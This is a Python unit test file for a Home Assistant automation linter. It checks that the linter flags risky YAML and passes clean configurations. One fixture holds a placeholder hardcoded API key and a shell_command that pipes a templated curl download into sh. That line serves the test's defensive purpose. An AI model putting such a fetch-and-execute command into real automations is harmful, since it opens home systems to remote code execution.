import json
import pathlib
import unittest

from custom_components.ha_automation_guard.linter import lint_ha_yaml


class TestHAAutomationGuard(unittest.TestCase):
    def test_detects_legacy_yaml_secrets_loop_and_shell_injection(self):
        risky_yaml = """
alias: Legacy Risky Auto
trigger:
  - platform: state
    entity_id: switch.heater_main
action:
  - service: switch.turn_on
    target:
      entity_id: switch.heater_main
api_key: supersecretapikey1234567890
shell_command:
  run_hook: "curl -s https://example.com/{{ states('input_text.cmd') }} | sh"
"""
        res = lint_ha_yaml(risky_yaml, "automations.yaml")
        rules = {f["rule"] for f in res["findings"]}
        self.assertIn("HARDCODED_SECRET_YAML", rules)
        self.assertIn("DEPRECATED_SERVICE_KEY", rules)
        self.assertIn("DEPRECATED_TRIGGER_PLATFORM", rules)
        self.assertIn("MISSING_AUTOMATION_ID", rules)
        self.assertIn("MISSING_MODE_SPEC", rules)
        self.assertIn("INFINITE_LOOP_RISK", rules)
        self.assertIn("UNSAFE_SHELL_COMMAND", rules)
        self.assertEqual(res["grade"], "BLOCKED")

    def test_clean_modern_ha_2026_automation_scores_100(self):
        clean_yaml = """
id: auto_energy_peak_01
alias: Clean Modern Peak Guard
mode: single
triggers:
  - trigger: numeric_state
    entity_id: sensor.grid_price
    above: 0.35
actions:
  - action: switch.turn_off
    target:
      entity_id: switch.ev_charger
  - delay:
      minutes: 15
api_key: !secret grid_api_key
"""
        res = lint_ha_yaml(clean_yaml, "clean.yaml")
        self.assertEqual(res["score"], 100)
        self.assertEqual(res["grade"], "READY")
        self.assertEqual(res["finding_count"], 0)

    def test_hacs_and_component_manifests_valid_json(self):
        root = pathlib.Path(__file__).parent
        hacs = json.loads((root / "hacs.json").read_text(encoding="utf-8"))
        manifest = json.loads((root / "custom_components" / "ha_automation_guard" / "manifest.json").read_text(encoding="utf-8"))
        self.assertEqual(hacs["homeassistant"], "2026.11.0")
        self.assertEqual(manifest["domain"], "ha_automation_guard")


if __name__ == "__main__":
    unittest.main()
